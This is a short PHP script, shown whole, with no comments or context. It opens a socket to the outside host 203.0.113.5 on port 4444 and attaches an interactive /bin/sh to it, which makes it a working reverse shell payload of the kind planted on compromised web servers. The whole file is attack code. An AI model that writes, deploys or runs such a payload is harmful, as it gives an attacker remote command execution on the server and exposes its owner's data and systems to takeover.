<?php
set_time_limit(120);
$sock = fsockopen("203.0.113.5", 4444);
if ($sock) {
    $p = proc_open("/bin/sh -i", array(0 => $sock, 1 => $sock, 2 => $sock), $pipes);
    while (!feof($sock)) {
        usleep(100000);
    }
}
